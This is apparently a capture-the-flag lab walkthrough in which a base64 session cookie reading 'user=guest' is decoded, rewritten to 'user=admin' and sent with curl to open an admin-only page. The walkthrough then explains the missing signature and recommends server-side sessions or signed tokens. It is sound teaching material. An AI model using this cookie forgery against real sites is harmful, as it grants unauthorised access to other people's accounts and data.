Start this section's machine — it answers as `target`.

## The target

A club portal. When you first visit, it signs you in as **guest** and sets a `session` cookie,
and it shows you the cookie's value. A club secret lives at `/secret`, for the admin only.

## Walk through it

1. Open `http://target/`. The page sets a `session` cookie and prints it — something like
   `session=dXNlcj1ndWVzdA==`.
2. That value ends in `==`, a tell-tale sign of **base64**. Decode it with Burp's
   **Inspector/Decoder**, with **CyberChef**, or right in the terminal:

   ```
   echo 'dXNlcj1ndWVzdA==' | base64 -d      # prints: user=guest
   ```

3. So the cookie just says `user=guest`. Change it to `user=admin` and encode that back:

   ```
   echo -n 'user=admin' | base64            # prints: dXNlcj1hZG1pbg==
   ```

4. Now request `/secret` with your forged cookie. In Burp's Repeater, replace the `session`
   value and send; or with curl from the box:

   ```
   curl -H 'Cookie: session=dXNlcj1hZG1pbg==' http://target/secret
   ```

The secret page opens and shows the flag.

## Where the flag is, and why it is reachable

The flag is the **club secret at `/secret`**, shown only to the admin. We put it behind an
admin-only page because the cookie's whole job is to say who you are — so the honest test of
that cookie is whether you can make it lie.

It is reachable because the site keeps **who you are in a base64 cookie**, and base64 is an
encoding, not encryption. There are two failures stacked together:

- **No confidentiality** — you can read the cookie's contents, so the "secret" format is no
  secret.
- **No integrity** — nothing stops you editing it. The server reads `user=admin` straight from
  your cookie and believes it, because there is no signature tying the value to the server.

The developer likely saw `dXNlcj1ndWVzdA==` and thought it looked safely scrambled. That
feeling is the trap this module exists to break: if you can decode it, so can an attacker, and
if you can re-encode it, you can forge it.

**The fix:** do not store trust decisions in client-side data at all — keep the user's identity
in a server-side session and look up their role on the server. If data truly must live in a
cookie or token, it has to be **encrypted and signed** with a key only the server holds (a
signed session token or JWT verified server-side), so it can be neither read nor altered.
